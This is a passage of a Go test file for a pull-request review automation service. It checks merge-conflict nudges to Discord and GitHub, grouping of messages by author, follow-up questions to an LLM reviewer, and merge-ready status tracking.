				t.Fatalf("expected resolved <@u-jcartu-99> mention in Discord message content, got %q", content)
			}
			if !strings.Contains(r.Raw, `"parse":["users"]`) {
				t.Fatalf("expected allowed_mentions users parse in Discord channel ping, got %s", r.Raw)
			}
		}
	}
	if !found {
		t.Fatalf("expected POST /channels/ch-autobot/messages, reqs=%+v", md.snapshot())
	}
	if _, err := e.st.CaseByNumber(ws.ID, 55); !errors.Is(err, store.ErrNotFound) {
		t.Fatalf("herding Discord ping must NOT auto-open a case file, got err=%v", err)
	}
}

func TestPRConflictSubHourMinutesSplit(t *testing.T) {
	md := startMockMergeDiscord(t)
	e := newEnv(t)
	gh := &recordingMergeGH{}
	e.ui.gh = gh
	now := time.Date(2026, 12, 6, 12, 0, 0, 0, time.UTC)
	e.ui.nowFn = func() time.Time { return now }

	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}
	pub, _, _ := ed25519.GenerateKey(nil)
	if err := e.st.SetDiscordBot(ws, "good-token", hex.EncodeToString(pub), derek); err != nil {
		t.Fatal(err)
	}

	raw := func(v any) json.RawMessage { b, _ := json.Marshal(v); return b }
	g := workflow.Graph{
		Nodes: []workflow.Node{
			{ID: "cf_dc", Type: workflow.PRConflict, Name: "PR Conflict (5m Discord)", Settings: raw(workflow.EventSettings{
				ConflictAfterHours: 0, ConflictAfterMinutes: 5, ConflictMaxPerSweep: 5,
			})},
			{ID: "dc1", Type: workflow.Post, Name: "Ping in #autobot", Settings: raw(workflow.PostSettings{
				Trial: false, Discord: true, DiscordChannel: "ch-autobot",
				Message: "{pr:author_discord} PR #{pr:number} needs rebase!",
			})},
			{ID: "cf_gh", Type: workflow.PRConflict, Name: "PR Conflict (24h GitHub)", Settings: raw(workflow.EventSettings{
				ConflictAfterHours: 24, ConflictAfterMinutes: 0, ConflictMaxPerSweep: 5,
			})},
			{ID: "gh1", Type: workflow.Post, Name: "GitHub Rebase Comment", Settings: raw(workflow.PostSettings{
				Trial: false, GitHub: true,
				Message: "Please rebase PR #{pr:number}.",
			})},
		},
		Links: []workflow.Link{
			{From: "cf_dc", Out: "out", To: "dc1", In: "in"},
			{From: "cf_gh", Out: "out", To: "gh1", In: "in"},
		},
	}
	if _, err := e.st.SaveWorkflow(ws.ID, workflow.PR, 0, string(raw(g)), derek); err != nil {
		t.Fatal(err)
	}
	if err := e.st.SetWorkflowLive(ws.ID, workflow.PR, true, derek); err != nil {
		t.Fatal(err)
	}
	_ = e.st.SaveItem(ws.ID, store.Item{
		Number: 56, Kind: "pr", Title: "Fast conflict", State: "open", Author: "jcartu",
		Body: "Discord: jcartu_dc", HeadSHA: "aaaa111122223333444455556666777788889999",
		Created: now, Updated: now,
	}, nil)
	gh.conflicts = []github.OpenPRConflict{
		{Number: 56, Title: "Fast conflict", Author: "jcartu", HeadSHA: "aaaa111122223333444455556666777788889999", Mergeable: "CONFLICTING"},
	}

	// t=0: conflict first detected; neither 5m Discord nor 24h GitHub fires.
	e.ui.scanCanvasPRConflicts(t.Context(), ws)
	if len(md.snapshot()) != 0 {
		t.Fatalf("t=0 should not fire Discord yet: %+v", md.snapshot())
	}

	// t=6m: 5m Discord fires, 24h GitHub stays quiet.
	now = now.Add(6 * time.Minute)
	e.ui.scanCanvasPRConflicts(t.Context(), ws)
	waitFor(t, "5m discord ping sent", func() bool {
		for _, r := range md.snapshot() {
			if r.Method == http.MethodPost && r.Path == "/channels/ch-autobot/messages" {
				return true
			}
		}
		return false
	})
	waitFor(t, "5m run done", func() bool {
		active, _ := e.st.ItemHasActiveRun(ws.ID, workflow.PR, 56)
		return !active
	})
	watch6m := e.ui.loadConflictWatch(ws.ID)
	if watch6m[56].FiredAt["cf_dc"] == "" {
		t.Fatalf("expected cf_dc to have fired at t=6m, got %+v", watch6m[56].FiredAt)
	}
	if watch6m[56].FiredAt["cf_gh"] != "" {
		t.Fatalf("expected cf_gh NOT to fire at t=6m, got %+v", watch6m[56].FiredAt)
	}

	// t=25h: 24h GitHub comment now fires.
	now = now.Add(25 * time.Hour)
	e.ui.scanCanvasPRConflicts(t.Context(), ws)
	watch25h := e.ui.loadConflictWatch(ws.ID)
	if watch25h[56].FiredAt["cf_gh"] == "" {
		t.Fatalf("expected cf_gh to fire at t=25h, got %+v", watch25h[56].FiredAt)
	}
	waitFor(t, "24h run done", func() bool {
		active, _ := e.st.ItemHasActiveRun(ws.ID, workflow.PR, 56)
		return !active
	})
}

func TestDiscordChannelPostGroupByAuthor(t *testing.T) {
	md := startMockMergeDiscord(t)
	e := newEnv(t)
	gh := &recordingMergeGH{}
	e.ui.gh = gh
	now := time.Date(2026, 12, 6, 16, 0, 0, 0, time.UTC)
	e.ui.nowFn = func() time.Time { return now }

	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}
	pub, _, _ := ed25519.GenerateKey(nil)
	if err := e.st.SetDiscordBot(ws, "good-token", hex.EncodeToString(pub), derek); err != nil {
		t.Fatal(err)
	}

	raw := func(v any) json.RawMessage { b, _ := json.Marshal(v); return b }
	g := workflow.Graph{
		Nodes: []workflow.Node{
			{ID: "cf_dc", Type: workflow.PRConflict, Name: "PR Conflict (5m Discord)", Settings: raw(workflow.EventSettings{
				ConflictAfterHours: 0, ConflictAfterMinutes: 0, ConflictMaxPerSweep: 5,
			})},
			{ID: "dc1", Type: workflow.Post, Name: "Ping Rebase Nudge", Settings: raw(workflow.PostSettings{
				Trial: false, Discord: true, DiscordChannel: "ch-autobot", GroupByAuthor: true,
				Message: "{pr:author_discord} Your PR(s) in {repo} have merge conflicts — please rebase when you have a moment:\n{pr}",
			})},
		},
		Links: []workflow.Link{{From: "cf_dc", Out: "out", To: "dc1", In: "in"}},
	}
	if _, err := e.st.SaveWorkflow(ws.ID, workflow.PR, 0, string(raw(g)), derek); err != nil {
		t.Fatal(err)
	}
	if err := e.st.SetWorkflowLive(ws.ID, workflow.PR, true, derek); err != nil {
		t.Fatal(err)
	}
	for _, num := range []int{101, 102, 103} {
		sha := fmt.Sprintf("bbbb000000000000000000000000000000000%03d", num)
		_ = e.st.SaveItem(ws.ID, store.Item{
			Number: num, Kind: "pr", Title: fmt.Sprintf("PR %d", num), State: "open", Author: "jcartu",
			Body: "Discord: jcartu_dc", HeadSHA: sha, Created: now, Updated: now,
		}, nil)
		gh.conflicts = append(gh.conflicts, github.OpenPRConflict{
			Number: num, Title: fmt.Sprintf("PR %d", num), Author: "jcartu", HeadSHA: sha, Mergeable: "CONFLICTING",
		})
	}

	e.ui.scanCanvasPRConflicts(t.Context(), ws)
	waitFor(t, "all 3 PR runs finished", func() bool {
		for _, num := range []int{101, 102, 103} {
			if active, _ := e.st.ItemHasActiveRun(ws.ID, workflow.PR, num); active {
				return false
			}
		}
		var sends, edits int
		for _, r := range md.snapshot() {
			if r.Method == http.MethodPost && r.Path == "/channels/ch-autobot/messages" {
				sends++
			}
			if r.Method == http.MethodPatch && strings.HasPrefix(r.Path, "/channels/ch-autobot/messages/") {
				edits++
			}
		}
		return sends == 1 && edits == 2
	})

	var sends, edits int
	var lastContent string
	for _, r := range md.snapshot() {
		if r.Method == http.MethodPost && r.Path == "/channels/ch-autobot/messages" {
			sends++
			lastContent, _ = r.Body["content"].(string)
		}
		if r.Method == http.MethodPatch && strings.HasPrefix(r.Path, "/channels/ch-autobot/messages/") {
			edits++
			lastContent, _ = r.Body["content"].(string)
		}
	}
	if sends != 1 || edits != 2 {
		t.Fatalf("expected 1 Discord send + 2 in-place edits for 3 PRs by same author, got sends=%d edits=%d", sends, edits)
	}
	for _, want := range []string{"<@u-jcartu-99>", "#101", "#102", "#103"} {
		if !strings.Contains(lastContent, want) {
			t.Fatalf("final grouped Discord message missing %q: %q", want, lastContent)
		}
	}

	// Still CONFLICTING on a new commit SHA must NOT re-notify during the same conflict episode!
	gh.conflicts[0].HeadSHA = "cccc000000000000000000000000000000000101"
	now = now.Add(10 * time.Minute)
	e.ui.scanCanvasPRConflicts(t.Context(), ws)
	time.Sleep(100 * time.Millisecond)
	var afterStillConf int
	for _, r := range md.snapshot() {
		if (r.Method == http.MethodPost || r.Method == http.MethodPatch) && strings.HasPrefix(r.Path, "/channels/ch-autobot/messages") {
			afterStillConf++
		}
	}
	if afterStillConf != 3 {
		t.Fatalf("still-conflicted push must NOT re-notify: want 3 total Discord calls, got %d", afterStillConf)
	}

	// Once fixed (MERGEABLE), watch clears; if a new conflict appears later (after 24h), it notifies again!
	gh.conflicts[0].Mergeable = "MERGEABLE"
	e.ui.scanCanvasPRConflicts(t.Context(), ws)
	gh.conflicts[0].Mergeable = "CONFLICTING"
	gh.conflicts[0].HeadSHA = "dddd000000000000000000000000000000000101"
	now = now.Add(25 * time.Hour)
	e.ui.scanCanvasPRConflicts(t.Context(), ws)
	waitFor(t, "fresh notification after conflict resolved and returned", func() bool {
		postCount := 0
		for _, r := range md.snapshot() {
			if r.Method == http.MethodPost && r.Path == "/channels/ch-autobot/messages" {
				postCount++
			}
		}
		return postCount == 2
	})
}

// TestPRConflictLeavesHeadSHAEmptyNoCaseAndRespectsCommentOptOut verifies that PR Conflict runs:
// 1. Leave workflow_runs.head_sha empty so HasReviewedHead & BacklogCount still treat unreviewed PRs as unreviewed.
// 2. Never auto-open a bogus case file via DiscordDM / ClosePR (trial or live).
// 3. Respect comment-level opt-out tags (#autobot:ignore by author or maintainer).
func TestPRConflictLeavesHeadSHAEmptyNoCaseAndRespectsCommentOptOut(t *testing.T) {
	md := startMockMergeDiscord(t)
	_ = md
	e := newEnv(t)
	gh := &recordingMergeGH{}
	e.ui.gh = gh

	now := time.Date(2026, 12, 6, 12, 0, 0, 0, time.UTC)
	e.ui.nowFn = func() time.Time { return now }

	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}
	_ = e.st.SetOptOutTag(ws, "#autobot:ignore", derek)

	raw := func(v any) json.RawMessage { b, _ := json.Marshal(v); return b }
	g := workflow.Graph{
		Nodes: []workflow.Node{
			{ID: "cf1", Type: workflow.PRConflict, Name: "Conflict Nudge", Settings: raw(workflow.EventSettings{
				ConflictAfterHours: 0, ConflictMaxPerSweep: 5,
			})},
			{ID: "dc1", Type: workflow.Post, Name: "Ping Author in Discord", Settings: raw(workflow.PostSettings{
				Trial: true, Discord: true, DiscordChannel: "ch-autobot", Message: "{pr:author_discord} please rebase {pr}",
			})},
		},
		Links: []workflow.Link{{From: "cf1", Out: "out", To: "dc1", In: "in"}},
	}
	if _, err := e.st.SaveWorkflow(ws.ID, workflow.PR, 0, string(raw(g)), derek); err != nil {
		t.Fatal(err)
	}
	if err := e.st.SetWorkflowLive(ws.ID, workflow.PR, true, derek); err != nil {
		t.Fatal(err)
	}
	_ = e.st.SaveItem(ws.ID, store.Item{
		Number: 90, Kind: "pr", Title: "Unreviewed conflicted PR", State: "open", Author: "alice", HeadSHA: "sha90", Created: now, Updated: now,
	}, nil)
	gh.conflicts = []github.OpenPRConflict{
		{Number: 90, Title: "Unreviewed conflicted PR", Author: "alice", HeadSHA: "sha90", Mergeable: "CONFLICTING"},
	}

	e.ui.scanCanvasPRConflicts(t.Context(), ws)
	waitFor(t, "conflict run done", func() bool {
		runs, _ := e.st.WorkflowRuns(ws.ID, 10)
		return len(runs) == 1 && runs[0].Status == "done"
	})

	// 1. head_sha must be empty so HasReviewedHead is false and BacklogCount still sees PR #90.
	if reviewed, err := e.st.HasReviewedHead(ws.ID, 90, "sha90"); err != nil || reviewed {
		t.Fatalf("PR Conflict run must NOT mark sha90 as reviewed: reviewed=%v err=%v", reviewed, err)
	}
	if cnt, err := e.st.BacklogCount(ws.ID, workflow.PR, 0); err != nil || cnt != 1 {
		t.Fatalf("BacklogCount must still include unreviewed PR #90 after conflict nudge: cnt=%d err=%v", cnt, err)
	}
	// 2. Trial DiscordDM must NOT auto-open a bogus case file on unreviewed PR #90.
	if _, err := e.st.CaseByNumber(ws.ID, 90); !errors.Is(err, store.ErrNotFound) {
		t.Fatalf("PR Conflict + DiscordDM must NOT open a case file on unreviewed PR #90; got err=%v", err)
	}

	// 3. Verify BlockersHTML drawer populates cleanly for Changes Requested scorecards,
	// and ValuePropURL includes the required .html suffix for published /p/<uuid>.html pages.
	card := e.ui.buildMergeCard(ws, store.MergeReadyItem{
		WorkspaceID: ws.ID, Number: 91, Title: "Blocked PR", Author: "alice", HeadSHA: "sha91", ReviewedSHA: "sha91",
		ValuePropPageUUID: "6f43690a-0186-491c-8e50-f7e773d44b57",
		ReviewSummary:     "### Recommendation: Changes Requested\n\n- **Blockers:** 1 · **Should fix:** 0 · **Subtract / Simplify:** 1 · **Nits:** 0",
		ReviewReport:      "### Recommendation: Changes Requested\n\n## Blockers\n- **Data race on shutdown** in `drain.rs:42`\n\n## Should Fix\nNone.\n\n## Subtract / Simplify\n- Inline helper.\n",
	}, workflow.ModelRef{}, wsTestInfo{})
	if card.BlockersCount != 1 || !strings.Contains(string(card.BlockersHTML), "Data race on shutdown") {
		t.Fatalf("expected BlockersCount=1 and BlockersHTML populated; got count=%d html=%q", card.BlockersCount, card.BlockersHTML)
	}
	if card.ValuePropURL != "/p/6f43690a-0186-491c-8e50-f7e773d44b57.html" {
		t.Fatalf("expected ValuePropURL with .html suffix, got %q", card.ValuePropURL)
	}

	// 4. Unknown mergeability (mergeable=nil, state="unknown") must NEVER classify as Pending CI Approval
	// or Ready to Merge, and prGateCache must preserve known dirty mergeability if GitHub briefly returns unknown.
	blocked, awaitingCI, _, hasConflict, _, _ := evaluatePRGate(&github.PRGate{
		State: "open", HeadSHA: "sha622", Mergeable: nil, MergeableState: "unknown", CIState: "awaiting_approval", AwaitingApproval: 2,
	}, "https://github.com/o/r/pull/622")
	if !blocked || awaitingCI || hasConflict {
		t.Fatalf("unknown mergeability with awaiting_approval: want blocked=true awaitingCI=false hasConflict=false, got %v %v %v", blocked, awaitingCI, hasConflict)
	}
	dirtyFalse := false
	var cache prGateCache
	cache.finishRefresh("1:622:sha622", &github.PRGate{State: "open", HeadSHA: "sha622", Mergeable: &dirtyFalse, MergeableState: "dirty", CIState: "awaiting_approval"})
	cache.finishRefresh("1:622:sha622", &github.PRGate{State: "open", HeadSHA: "sha622", Mergeable: nil, MergeableState: "unknown", CIState: "awaiting_approval"})
	gotGate, found, needsRefresh := cache.lookup("1:622:sha622")
	if !found || !needsRefresh || gotGate.Mergeable == nil || *gotGate.Mergeable || gotGate.MergeableState != "dirty" {
		t.Fatalf("cache should preserve prior dirty mergeability while marking stale; found=%v refresh=%v gate=%+v", found, needsRefresh, gotGate)
	}
}

// TestMergeReadyAskFrontierFollowUpCanvasFlow verifies the end-to-end canvas-first PR Follow-up flow:
// 1. Follow-up-only MergeQueue blocks never shadow the main MergeQueue block's Discord channel.
// 2. /merge-ready swaps "Frontier Review" to "Ask Frontier Follow-up" when already reviewed by the Super Agent.
// 3. Submitting a follow-up question starts the canvas PR Follow-up workflow with {run:question} and
//    {run:requested_by}, leaves head_sha empty, appends a collapsible drawer without overwriting the main review.
func TestMergeReadyAskFrontierFollowUpCanvasFlow(t *testing.T) {
	e := newEnv(t)
	gh := &recordingMergeGH{}
	e.ui.gh = gh

	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}
	prov, err := e.st.CreateProvider(store.ProviderEdit{Name: "LLM", Kind: store.KindOpenAI, Endpoint: "http://127.0.0.1:1/v1", Key: "k"}, derek)
	if err != nil {
		t.Fatal(err)
	}
	_ = e.st.LendProvider(prov, []int64{ws.ID}, derek)

	raw := func(v any) json.RawMessage { b, _ := json.Marshal(v); return b }
	g := workflow.Graph{
		Defaults: workflow.ModelDefaults{Super: workflow.ModelRef{Provider: prov.ID, Model: "gemini-4-neon"}},
		Nodes: []workflow.Node{
			{ID: "ev1", Type: "pr_ready", Name: "PR First Ready"},
			{ID: "mqmain", Type: workflow.MergeQueue, Name: "Merge Queue", Settings: raw(workflow.MergeQueueSettings{
				ReviewReport: "{input.report}", Trial: false,
			})},
			{ID: "fu1", Type: workflow.PRFollowUp, Name: "PR Follow-up"},
			{ID: "ce1", Type: workflow.CaseEntry, Name: "Investigate", Settings: raw(workflow.CaseEntrySettings{
				Entry: "Verified against selene for {run:requested_by}: {run:question} -> looks safe at drain.rs:42.",
			})},
			{ID: "mqfu", Type: workflow.MergeQueue, Name: "Merge Queue (Follow-up)", Settings: raw(workflow.MergeQueueSettings{
				FollowUp: "{input}", Trial: false,
			})},
		},
		Links: []workflow.Link{
			{From: "ev1", Out: "out", To: "mqmain", In: "in"},
			{From: "fu1", Out: "out", To: "ce1", In: "in"},
			{From: "ce1", Out: "out", To: "mqfu", In: "in"},
		},
	}
	if _, err := e.st.SaveWorkflow(ws.ID, workflow.PR, 0, string(raw(g)), derek); err != nil {
		t.Fatal(err)
	}
	if err := e.st.SetWorkflowLive(ws.ID, workflow.PR, true, derek); err != nil {
		t.Fatal(err)
	}

	// Seed PR #95 already reviewed by gemini-4-neon (AlreadySuper=true).
	c95, _, _ := seedPRReview(t, e, ws, 95, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "Selene drain optimization", author: "alice", association: "MEMBER",
		headSHA: "sha95", reviewedSHA: "sha95",
		summary:    "### Recommendation: Ready To Merge\n\n- **Blockers:** 0 · **Should fix:** 0\n\nOriginal frontier review intact.",
		risk:       "Low",
		finalModel: "gemini-4-neon",
	})
	_ = e.st.SetCaseValue(c95.UUID, "merge_queue:review_report", "Original frontier review report.", "mqmain")
	gh.conflicts = []github.OpenPRConflict{{Number: 95, Title: "Selene drain optimization", Author: "alice", HeadSHA: "sha95", BaseRef: "main", Mergeable: "MERGEABLE"}}

	// 2. /merge-ready shows "Ask Frontier Follow-up" (NOT "Frontier Review (gemini-4-neon)") for #95.
	c := e.signIn("derek")
	code, body := c.get("/w/o/r/merge-ready")
	if code != http.StatusOK {
		t.Fatalf("GET /merge-ready: %d", code)
	}
	if !strings.Contains(body, "Ask Frontier Follow-up") || strings.Contains(body, `data-frontier-open`) {
		t.Fatalf("expected Ask Frontier Follow-up button (not Frontier Review) on already-super PR #95")
	}

	// 3. Submit a follow-up question via POST /merge-ready/95/followup and wait for the canvas workflow to finish.
	pcode, loc, _ := c.post("/w/o/r/merge-ready/95/followup", url.Values{
		"csrf":     {c.csrf()},
		"from":     {"/w/o/r/merge-ready"},
		"question": {"Check interaction with selene prefix cache"},
	})
	if pcode != http.StatusSeeOther || !strings.Contains(loc, "/w/o/r/workflow-runs/") {
		t.Fatalf("POST followup: code=%d loc=%q", pcode, loc)
	}
	waitFor(t, "followup run done", func() bool {
		runs, _ := e.st.WorkflowRuns(ws.ID, 10)
		for _, r := range runs {
			if r.EventNode == "fu1" {
				return r.Status == "done"
			}
		}
		return false
	})

	// Verify main review was NOT overwritten, follow-up run left head_sha empty, and drawer renders on /merge-ready.
	vals, _ := e.st.CaseValues(c95.UUID)
	if vals["merge_queue:review_report"] != "Original frontier review report." {
		t.Fatalf("follow-up must not overwrite main review report; got %q", vals["merge_queue:review_report"])
	}
	runs, _ := e.st.WorkflowRuns(ws.ID, 10)
	for _, r := range runs {
		if r.EventNode == "fu1" && r.HeadSHA != "" {
			t.Fatalf("PR Follow-up run must leave head_sha empty, got %q", r.HeadSHA)
		}
	}
	_, bodyAfter := c.get("/w/o/r/merge-ready")
	if !strings.Contains(bodyAfter, "Frontier Follow-up: Check interaction with selene prefix cache") ||
		!strings.Contains(bodyAfter, "Verified against selene for derek: Check interaction with selene prefix cache") {
		t.Fatalf("expected rendered Frontier Follow-up drawer on /merge-ready; followups=%q", vals["merge_ready:followups"])
	}
	// Verify the completed PR Follow-up run (head_sha="") did NOT clobber ReviewedSHA or LatestRunID.
	it95, err := e.st.MergeReadyPR(ws.ID, 95)
	if err != nil {
		t.Fatalf("MergeReadyPR(95): %v", err)
	}
	if it95.ReviewedSHA != "sha95" {
		t.Fatalf("PR Follow-up run clobbered ReviewedSHA: got %q, want sha95", it95.ReviewedSHA)
	}
}

// TestMergeReadyFreshWhileOptionalApprovalWaiting proves that once a PR run's Merge Queue block
// publishes a fresh verdict for the current head_sha, /merge-ready and MergeReadyPR(s) immediately
// treat the PR as Fresh (Ready to merge) even while optional downstream steps (such as Approve Test
// Run waiting 24h or Test Engineer executing) keep workflow_runs.status = 'running'.
func TestMergeReadyFreshWhileOptionalApprovalWaiting(t *testing.T) {
	e := newEnv(t)
	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}

	// 1. Seed Round 1 (done) on sha1 with Request Changes.
	c750, run1, _ := seedPRReview(t, e, ws, 750, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title:       "selene: compact metadata catalog",
		author:      "dev",
		association: "CONTRIBUTOR",
		headSHA:     "eaa85f5d9162cad5503b13bb6e31a5bd27e89906",
		reviewedSHA: "eaa85f5d9162cad5503b13bb6e31a5bd27e89906",
		summary:     "### Recommendation: Request Changes\n\n- **Blockers:** 1\n",
		risk:        "medium",
		finalModel:  "gemini-4-neon",
	})

	// 2. Author pushes sha2; update indexed PR head_sha.
	const sha2 = "2f057eeb12d40a5d78d3b09a819998ad1032c8bd"
	if err := e.st.SavePull(ws.ID, 750, store.PullInfo{
		State: "open", Base: "main", HeadRef: "feat", HeadSHA: sha2,
	}); err != nil {
		t.Fatal(err)
	}

	// 3. Start Round 2 on sha2 that stays status='running' (simulating Approve Test Run waiting 24h
	// or Test Engineer running) AFTER MergeQueue already published Ready To Merge.
	run2, err := e.st.StartWorkflowRun(store.WorkflowRun{
		WorkspaceID: ws.ID, Kind: workflow.PR, EventNode: "ev1", Item: 750, HeadSHA: sha2,
		Graph: `{"nodes":[],"links":[]}`,
	}, []string{"ev1", "mq1", "ap1"}, derek)
	if err != nil {
		t.Fatal(err)
	}
	run2Rec, err := e.st.WorkflowRun(run2)
	if err != nil {
		t.Fatal(err)
	}
	rs := &runState{
		ws:  ws,
		run: run2Rec,
		it:  &item{kind: workflow.PR, number: 750, title: "selene: compact metadata catalog", author: "dev"},
	}
	mqNode := workflow.Node{ID: "mq1", Type: workflow.MergeQueue, Name: "Merge Queue"}
	mq := workflow.MergeQueueSettings{
		ReviewReport:  "{input.report}",
		ReviewSummary: "{input.summary}",
		Trial:         true,
	}
	out := e.ui.mergeQueueStep(t.Context(), rs, mqNode, mq, map[string]string{
		"input.report":  "### Recommendation: Ready To Merge\n\nAll blockers cleared on 2f057ee.",
		"input.summary": "### Recommendation: Ready To Merge\n\nAll blockers cleared.",
		"input.model":   "gemini-4-neon",
	})
	if out.err != nil {
		t.Fatalf("mergeQueueStep: %v", out.err)
	}

	// Verify run2 is still 'running' (NOT 'done') and case_values recorded freshness metadata.
	gotRun2, _ := e.st.WorkflowRun(run2)
	if gotRun2.Status != "running" {
		t.Fatalf("expected run2 to still be running, got %q", gotRun2.Status)
	}
	vals, _ := e.st.CaseValues(c750.UUID)
	if vals["merge_queue:reviewed_sha"] != sha2 {
		t.Fatalf("expected merge_queue:reviewed_sha=%q, got %q", sha2, vals["merge_queue:reviewed_sha"])
	}

	// 4. Both batch MergeReadyPRs AND single MergeReadyPR must report Fresh on sha2 with run2!
	list, err := e.st.MergeReadyPRs([]int64{ws.ID})
	if err != nil || len(list) != 1 {
		t.Fatalf("MergeReadyPRs: len=%d err=%v", len(list), err)
	}
	if list[0].ReviewedSHA != sha2 || list[0].LatestRunID != run2 || list[0].RunCount != 2 {
		t.Fatalf("batch MergeReadyPRs stale: reviewedSHA=%q (want %q) latestRun=%d (want %d, old=%d) runCount=%d (want 2)",
			list[0].ReviewedSHA, sha2, list[0].LatestRunID, run2, run1, list[0].RunCount)
	}
	if prIsStale(list[0].HeadSHA, list[0].ReviewedSHA) {
		t.Fatalf("PR #750 must NOT be stale once MergeQueue published for sha2")
	}

	single, err := e.st.MergeReadyPR(ws.ID, 750)
	if err != nil {
		t.Fatalf("MergeReadyPR(750): %v", err)
	}
	if single.ReviewedSHA != sha2 || single.LatestRunID != run2 || single.RunCount != 2 {
		t.Fatalf("single MergeReadyPR stale: reviewedSHA=%q latestRun=%d runCount=%d",
			single.ReviewedSHA, single.LatestRunID, single.RunCount)
	}

	// 5. GET /merge-ready renders #750 in Ready to merge (not buried in Stale / new commits).
	c := e.signIn("derek")
	code, html := c.get("/w/o/r/merge-ready")
	if code != http.StatusOK {
		t.Fatalf("GET /merge-ready: %d", code)
	}
	if !strings.Contains(html, "#750") || !strings.Contains(html, "Ready to merge") {
		t.Fatalf("expected #750 in Ready to merge tab")
	}
	if strings.Contains(html, "Stale · new commits") {
		t.Fatalf("PR #750 must NOT show Stale badge once MergeQueue published for current head_sha")
	}
	if issues, ierr := e.st.CheckStateInvariants(ws.ID); ierr != nil || len(issues) != 0 {
		t.Fatalf("CheckStateInvariants expected 0 issues, got err=%v issues=%+v", ierr, issues)
	}
}

// TestTestingCanvasEndToEndAndFailedTestDemotesReady proves the decoupled PR -> Testing canvas
// architecture and atomic pr_queue_state invariants end-to-end:
//  1. PR review publishes Ready To Merge + optional additive Test Recommendation; PR stays in
//     Ready to merge with the Experimental Testing drawer and collapsed Test Recommendation.
//  2. Clicking "Send to Testing" dispatches cleanly to the dedicated Testing canvas (kind="testing")
//     using the Test Requested trigger (no PR-canvas Test Engineer node needed), hydrating {test:recommendation}.
//  3. A FAILING test report from the Testing canvas immediately demotes the PR out of Ready to merge
//     into Changes Requested (rework needed) while preserving ReviewedSHA and RunCount.
//  4. A PASSING test report restores Ready to merge and switches the CTA to subtle "Re-run Testing".
//  5. Advancing head_sha and re-reviewing clears prior commit test state atomically, with 0 invariant issues.
func TestTestingCanvasEndToEndAndFailedTestDemotesReady(t *testing.T) {
	e := newEnv(t)
	gh := &recordingMergeGH{}
	e.ui.gh = gh
	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}
	m, _, err := e.st.AddMachine(ws.ID, "spark-1", derek)
	if err != nil {
		t.Fatal(err)
	}
	e.ui.live.set(m.ID, protocol.Status{})

	raw := func(v any) json.RawMessage { b, _ := json.Marshal(v); return b }

	// Configure a live dedicated Testing canvas: Test Requested -> CaseEntry (simulating Test Engineer
	// reading {test:recommendation} and reporting Verdict: FAIL) -> Merge Queue (additive test_report).
	tg := workflow.Graph{
		Nodes: []workflow.Node{
			{ID: "tr1", Type: workflow.TestRequested, Name: "Test Requested"},
			{ID: "ce1", Type: workflow.CaseEntry, Name: "Test Engineer", Settings: raw(workflow.CaseEntrySettings{
				Entry:    "## Hardware Test Results\n**Verdict:** FAIL — memory leak reproduced under {test:recommendation}",
				Finalize: true,
			})},
			{ID: "mqtest", Type: workflow.MergeQueue, Name: "Publish Test Report", Settings: raw(workflow.MergeQueueSettings{
				TestReport: "{input.report}",
				Trial:      true,
			})},
		},
		Links: []workflow.Link{
			{From: "tr1", Out: "out", To: "ce1", In: "in"},
			{From: "ce1", Out: "out", To: "mqtest", In: "in"},
		},
	}
	if err := tg.Check(workflow.Testing); err != nil {
		t.Fatalf("Testing graph Check: %v", err)
	}
	if _, err := e.st.SaveWorkflow(ws.ID, workflow.Testing, 0, string(raw(tg)), derek); err != nil {
		t.Fatal(err)
	}
	if err := e.st.SetWorkflowLive(ws.ID, workflow.Testing, true, derek); err != nil {
		t.Fatal(err)
	}

	// 1. Seed PR #810 reviewed Ready To Merge on sha1, then attach optional Test Recommendation additively.
	const sha1 = "1111111111111111111111111111111111111111"
	c810, run1, _ := seedPRReview(t, e, ws, 810, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "selene: zero-copy kv page reuse", author: "alice", association: "CONTRIBUTOR",
		headSHA: sha1, reviewedSHA: sha1,
		summary:    "### Recommendation: Ready To Merge\n\n- **Blockers:** 0 · **Should fix:** 0\n",
		risk:       "medium",
		finalModel: "gemini-4-neon",
	})
	if err := e.st.UpsertPRQueueReview(ws.ID, 810, store.PRQueueReviewUpdate{
		CaseUUID:      c810.UUID,
		ReviewedSHA:   sha1,
		RunID:         run1,
		ReviewedAt:    time.Now().UTC(),
		ReviewSummary: "### Recommendation: Ready To Merge\n\n- **Blockers:** 0 · **Should fix:** 0\n",
		ReviewReport:  "### Recommendation: Ready To Merge\n\nClean review.",
		HasMergeRisk:  true,
		MergeRisk:     "medium",
		Model:         "gemini-4-neon",
	}); err != nil {
		t.Fatal(err)
	}
	recText := "- **What to cover:** KV page eviction under backpressure\n- **Est. time:** ~6 min\n- **Hardware:** spark-1\n- **Expected benefit:** Catch page leak risk"
	if err := e.st.SetPRQueueTestRecommendation(ws.ID, 810, c810.UUID, sha1, recText); err != nil {
		t.Fatal(err)
	}
	gh.conflicts = []github.OpenPRConflict{{Number: 810, Title: "selene: zero-copy kv page reuse", Author: "alice", HeadSHA: sha1, BaseRef: "main", Mergeable: "MERGEABLE"}}

	// Verify #810 stays Ready to merge with Experimental Testing row, collapsed Test Recommendation, and Send to Testing CTA.
	c := e.signIn("derek")
	code, html := c.get("/w/o/r/merge-ready")
	if code != http.StatusOK {
		t.Fatalf("GET /merge-ready: %d", code)
	}
